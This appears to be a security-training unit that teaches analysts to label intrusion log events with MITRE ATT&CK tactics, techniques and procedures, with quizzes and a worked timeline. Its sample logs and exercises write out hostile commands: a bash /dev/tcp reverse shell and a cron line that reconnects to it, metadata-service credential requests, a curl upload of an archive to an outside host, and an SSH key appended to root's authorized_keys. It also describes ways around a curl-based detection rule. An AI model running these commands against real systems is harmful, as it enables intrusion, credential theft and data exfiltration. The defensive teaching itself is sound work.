## Naming Behaviors: Tactics, Techniques, Procedures

### Advance Organizer

Your running timeline already says **who did what to which target, and when**. This unit adds three labels to each row: **why** the attacker did it, **how** in general, and **exactly how** on your systems.

| You already have | What this unit adds |
| --- | --- |
| **Anchor to timeline** (ch04.it04): you start at one trusted event, trace back to cause and forward to impact. | Each traced event gets a goal and a method. |
| **Persistence** (ch01.it08): some changes, such as keys and cron jobs, outlive the process that made them. | Those changes share a named goal. |
| **API trails** (ch02.it06): attacker behavior shows up as sequences of control-plane requests. | Each request gets a method name. |
| **Volume and rarity** (ch03.it07): unusual upload size and rare destinations suggest data leaving. | You state how far that evidence supports a name. |

The shared vocabulary is **ATT&CK**, MITRE's public catalogue of observed attacker behavior. Its **matrix** is a table in which columns are goals and cells are methods. This unit uses version 20, released on October 13, 2026, with 15 Enterprise tactics. [skillthropic](https://www.skillthropic.com/blog/mitre-attack-v20-whats-new)

> [!question] Entry Prediction  
> Two process records come from two different hosts. Both hosts accept token-free requests to the instance metadata service.
>
> 
>
```text
A  execve argv=["curl","-s","http://169.254.169.254/latest/meta-data/iam/security-credentials/web-app-role"]
B  execve argv=["python3","-c","import urllib.request as u; print(u.urlopen('http://169.254.169.254/latest/meta-data/iam/security-credentials/web-app-role').read())"]
```
>
> 1. In one phrase, what do both records do?
> 2. In one phrase, why would an attacker want that?
> 3. A rule fires when the program is `curl` and the arguments contain `169.254.169.254`. Which record does it catch?

> [!check]- Answer & Why
>
> 1. Both ask the metadata service for the machine role's temporary credentials. That is the **method**.
> 2. To obtain a secret they can use. That is the **goal**.
> 3. Only A. The goal and method match, but the **implementation** differs, and the rule was written against one implementation.

### Chunked Structure & Dual Coding

#### 1. Start from the raw records

This unit follows one intrusion on 2026-03-14. All times are UTC. Parent process 990 is the web service, `node /srv/app/server.js`.

```text
HOST web-01 (execve and connect records, arguments decoded)
02:14:07.101 execve  pid=4120 ppid=990  uid=33 argv=["bash","-c","bash -i >& /dev/tcp/203.0.113.45/4444 0>&1"]
02:14:07.109 connect pid=4121 ppid=4120 uid=33 dst=203.0.113.45:4444
02:14:07.113 execve  pid=4121 ppid=4120 uid=33 argv=["bash","-i"]
02:18:30.550 execve  pid=4188 ppid=4121 uid=33 argv=["curl","-s","http://169.254.169.254/latest/meta-data/iam/security-credentials/web-app-role"]
02:31:02.004 execve  pid=4302 ppid=4121 uid=33 argv=["tar","czf","/tmp/.c.tgz","/srv/app/uploads"]
02:31:39.870 execve  pid=4310 ppid=4121 uid=33 argv=["curl","-sT","/tmp/.c.tgz","https://drop.example.net/u"]

CLOUD audit (trimmed, field names shortened)
02:23:05 AssumeRole  sourceIP=198.51.100.77
         caller=assumed-role/web-app-role/i-0abc123  accessKeyId=ASIA…W1
         roleArn=role/ops-admin  sessionName=maintenance  issuedKeyId=ASIA…X2

EGRESS flow (payload encrypted)
02:31:40–02:38:12 src=10.0.1.15:51544 dst=198.51.100.200:443 SNI=drop.example.net
         bytes_out=412,000,000  bytes_in=1,900,000
```

#### 2. The three labels

| Level | Question | ATT&CK ID | Where it comes from |
| --- | --- | --- | --- |
| **Tactic** | Why? The attacker's goal | `TA0006` | Your conclusion |
| **Technique** | How? The general method | `T1552`, narrowed to `T1552.005` | Your classification |
| **Procedure** | Exactly how? The concrete implementation | None of its own | The record: program, arguments, API call, identity |

A suffix such as `.005` marks a **sub-technique**, which is a narrower technique. Together the three levels are often shortened to **TTPs**.

#### 3. One goal, one method, many implementations

```mermaid
flowchart TD
    T["TACTIC: Credential Access (TA0006)<br/>Why: obtain a secret"]
    Q["TECHNIQUE: Cloud Instance Metadata API (T1552.005)<br/>How: get role keys from the metadata service"]
    P1["PROCEDURE A<br/>curl from a shell"]
    P2["PROCEDURE B<br/>python3 one-liner"]
    P3["PROCEDURE C<br/>web app tricked into fetching the URL"]
    T --> Q
    Q --> P1
    Q --> P2
    Q --> P3
```

#### 4. Worked examples

Label from the bottom up, in four steps: **procedure** (copy what you see), **technique** (name the method), **tactic** (name the gain), **grade** (separate what was observed from what you concluded).

**Example 1: the metadata request at 02:18:30**

1. **Procedure:** `curl -s` to the metadata credentials path for `web-app-role`, run as user 33 from the interactive shell. You copy this first because it is the only part the sensor saw.
2. **Technique:** `T1552.005`. The address and path identify a request for role keys. The name leaves out `curl` because Python doing the same thing would be the same method.
3. **Tactic:** Credential Access. The attacker gains a key. Listing what exists in the account would be a different goal, Discovery.
4. **Grade:** `[Confirmed]` that the request was launched. `[Inference]` that a key came back, since this record holds no response. The later use of this instance's role from an outside address strongly supports it.

**Example 2: the shell at 02:14:07**

1. **Procedure:** Bash opens a TCP connection to `203.0.113.45:4444` and attaches an interactive shell's input and output to it.
2. **Techniques:** two, because two separate things happen. `T1059.004` (Unix Shell) runs the commands. `T1095` (Non-Application Layer Protocol) carries them over bare TCP.
3. **Tactics:** Execution, and Command and Control (steering the host remotely).
4. **Grade:** `[Confirmed]`. The connect and execve records share a process ID, and later commands are children of that shell.

**Example 3: how the attacker got in**

1. **Procedure:** `[Unverified]`. No web request log is in hand, so the malicious input is unknown.
2. **Technique:** `T1190` (Exploit Public-Facing Application), `[Inference]` from a web service spawning a shell.
3. **Tactic:** Initial Access.
4. **Grade:** A competing hypothesis is a malicious package inside the application. Web request logs around 02:14:07 are the query that could disprove your first explanation.

`T1190` also does not state the **root cause**. The root cause is the specific weakness, such as one request field being passed into a shell command.

#### 5. The annotated running timeline

**Foothold on the host** (the web service to reverse shell shape from ch01.it07)

| UTC | Procedure | Technique | Tactic | Grade |
| --- | --- | --- | --- | --- |
| 02:14:07 | `node` spawns `bash -c` | `T1190` Exploit Public-Facing Application | Initial Access | `[Inference]` |
| 02:14:07 | `bash -i` over TCP 4444 | `T1059.004` Unix Shell and `T1095` Non-Application Layer Protocol | Execution and Command and Control | `[Confirmed]` |
| 02:18:30 | `curl` to metadata service | `T1552.005` Cloud Instance Metadata API | Credential Access | `[Confirmed]` request |

**Control plane** (the API behavior from ch02.it06)

| UTC | Procedure | Technique | Tactic | Grade |
| --- | --- | --- | --- | --- |
| 02:21:12 | `GetCallerIdentity` with the role key from `198.51.100.77` | `T1078.004` Cloud Accounts | Initial Access (into the cloud account) | Use `[Confirmed]`, tactic `[Inference]` |
| 02:21:40 | `ListUsers` | `T1087.004` Cloud Account discovery | Discovery | `[Confirmed]` |
| 02:23:05 | `AssumeRole` into `ops-admin` | `T1548.005` Temporary Elevated Cloud Access | Privilege Escalation | `[Inference]`, since `T1078.004` is also defensible |
| 02:24:10 | `CreateAccessKey` for user `backup-svc` with the `ops-admin` session | `T1098.001` Additional Cloud Credentials | Persistence | `[Confirmed]` |

**Data leaving** (the volume and rarity evidence from ch03.it07)

| UTC | Procedure | Technique | Tactic | Grade |
| --- | --- | --- | --- | --- |
| 02:31:02 | `tar czf` of the uploads folder | `T1560.001` Archive via Utility | Collection | `[Confirmed]` launch |
| 02:31:39 | `curl -T` of the archive over HTTPS, matching a flow of about 217 bytes out per byte in | `T1048.002` Exfiltration Over Asymmetric Encrypted Non-C2 Protocol | Exfiltration | `[Inference]`, since the flow hides the contents |

The 02:24:10 row matters for response. Stopping `web-01` would leave the new `backup-svc` key working.

#### 6. Your turn

> [!question] Faded Example 1  
> On `web-02`, a process with user 33 runs `crontab -`. A file-write watch shows this new line in that user's crontab:
>
> `*/5 * * * * bash -c 'bash -i >& /dev/tcp/203.0.113.45/4444 0>&1'`
>
> The technique is `T1053.003` (Cron), which ATT&CK lists under Execution, Persistence and Privilege Escalation. Write the procedure, choose the main tactic, and justify it.

> [!check]- Answer & Why  
> **Procedure:** user 33 installs a crontab line that reconnects to `203.0.113.45:4444` every five minutes.
>
> **Tactic:** Persistence. The attacker gains a way back after the current shell dies. It is not Privilege Escalation, because the job still runs as user 33. A technique can sit under several tactics, so your evidence picks the one that applies.

> [!question] Faded Example 2  
> A host sends 300 MB to a rarely seen address on port 443. Its process records for that period were lost. Fill in procedure, technique and tactic, with grades.

> [!check]- Answer & Why  
> **Tactic:** Exfiltration, `[Inference]`. A backup to a new vendor is a competing hypothesis.
>
> **Technique:** undetermined. The flow cannot show whether this shares the attacker's control channel (`T1041`), uses a separate protocol (`T1048`), or goes to a legitimate web service (`T1567`).
>
> **Procedure:** `[Unverified]`. No record shows which program sent what. A blank label is more accurate than a guessed one.

### Discriminative Contrast

| Confusable pair | First | Second | Test |
| --- | --- | --- | --- |
| Tactic vs. technique | Persistence | Cron | "In order to get ___" takes a tactic. "By using ___" takes a technique. |
| Technique vs. procedure | Cloud Instance Metadata API | Your `python3 -c` command | Swap the tool. The technique holds and the procedure changes. |
| Sub-technique vs. procedure | Unix Shell | `bash -c` with `/dev/tcp/203.0.113.45/4444` | A sub-technique is a catalogue category. A procedure carries the real values. |
| `T1041` vs. `T1048.002` | Archive sent back through the control connection | Archive sent over separate HTTPS | Same channel as the attacker's control, or a different one? |

#### Tagged is not covered

The misconception: **"Every technique on the matrix has a tagged rule, so the environment is covered."**

Take the `curl` rule from your prediction, tagged `T1552.005`. Its matrix cell turns green.

| Procedure | What the host records | Rule fires? |
| --- | --- | --- |
| `curl` from a shell | execve of `curl` | Yes |
| `python3` one-liner | execve of `python3` | No |
| Web app tricked into fetching the URL (server-side request forgery) | No new process, only the app's own connection, if connections are recorded | No |

The third row is hard. The cloud audit and egress logs do not record metadata requests, and the app may contact that service legitimately.

A tag can also be true and useless. Suppose a `T1059.004` rule fires on every shell launch, 20,000 per day, of which 2 are malicious. It catches both, yet its precision is $2/20{,}000 = 0.01\%$.

So ask three things of each green cell:

1. Are the records for this procedure **collected**?
2. Does the rule's condition **match** them?
3. How much **benign** activity also matches?

Collecting more logs helps only with the first.

MITRE's own guidance notes that one technique may have many procedures, and they cannot all be known in advance. A September 2026 MITRE-affiliated study of 144 public Windows rules found that they were mapped to 84 techniques, but only 26 had any implementation meaningfully detected. The same post also reports 64 of the 84 with no coverage, which does not add up with 26, so treat the exact counts with caution. It tested Windows logs, so the figures do not measure Linux or cloud coverage. [medium](https://medium.com/mitre-attack/how-to-be-a-savvy-attack-consumer-63e45b8e94c9)[ctid.mitre.org](https://ctid.mitre.org/blog/2026/09/29/windows-security-case-study/)

Tags also age. Version 19 split Defense Evasion into two tactics, Stealth and Defense Impairment. Record the ATT&CK version beside your labels. [attack.mitre.org](https://attack.mitre.org/resources/updates/updates-april-2026/)

### Exit Check (Retrieval & Discrimination)

> [!question] 1. Annotate a new record  
> `execve uid=0 argv=["sh","-c","echo 'ssh-ed25519 AAAA…' >> /root/.ssh/authorized_keys"]`
>
> Give the procedure, a technique name, the tactic, and your grade.

> [!check]- Answer & Why  
> **Procedure:** a root shell appends an SSH public key to root's `authorized_keys`.
>
> **Technique:** SSH Authorized Keys (`T1098.004`). **Tactic:** Persistence, because the key permits a later login after this process ends.
>
> **Grade:** `[Confirmed]` that the command was launched. `[Inference]` that the file changed, until a file-write record shows it.

> [!question] 2. Sort these into tactic, technique or procedure
>
> - (a) "They wanted to keep access."
> - (b) "They used cron."
> - (c) "They installed a five-minute crontab line for user 33 that connects to `203.0.113.45:4444`."
> - (d) "Unix Shell."

> [!check]- Answer & Why  
> (a) is a tactic, because it states a goal. (b) is a technique, because it names a general method. (c) is a procedure, because it has this intrusion's actual values. (d) is a technique (specifically a sub-technique), because it is a catalogue category with no host details.

> [!question] 3. Transfer  
> The `ops-admin` session calls `StopLogging` on the audit trail. An old dashboard labels this "Defense Evasion". What is wrong, and what goal would you record?

> [!check]- Answer & Why  
> The label predates version 19. Record **Defense Impairment** (`TA0112`), with technique `T1685.002`, Disable or Modify Cloud Log. The attacker is weakening a defense, which differs from merely staying unnoticed. The procedure is the `StopLogging` call with its trail, session, key and source address. [attack.mitre.org](https://attack.mitre.org/techniques/T1685%2F002/)

> [!question] 4. Challenge the claim  
> "We have a tagged rule for every technique in this timeline, so we would catch this next time." Give one counterexample and name what you would check.

> [!check]- Answer & Why  
> **Counterexample:** a rule for `T1552.005` that watches `curl` misses the same technique done with `python3`.
>
> **Check:** whether each procedure's records are collected, whether the condition matches them, and how much benign activity also matches. A tag says where a rule was filed, not what it can observe.

### Retention Anchors

- **Tactic = why. Technique = how. Procedure = exactly how, here.**
- The log shows the procedure's traces. The technique and tactic are labels you add, so **grade them**.
- **Swap the tool:** if the name survives, it is a technique. If the description changes, that part is procedure.
- One behavior can carry **several techniques**, and one technique can serve **several tactics**.
- **Unknown is a valid entry.** Do not invent a procedure from a flow record.
- **Green cell ≠ covered:** collected? matches? precise?
- **Technique ≠ root cause:** `T1190` names the method of entry, not the flaw that allowed it.
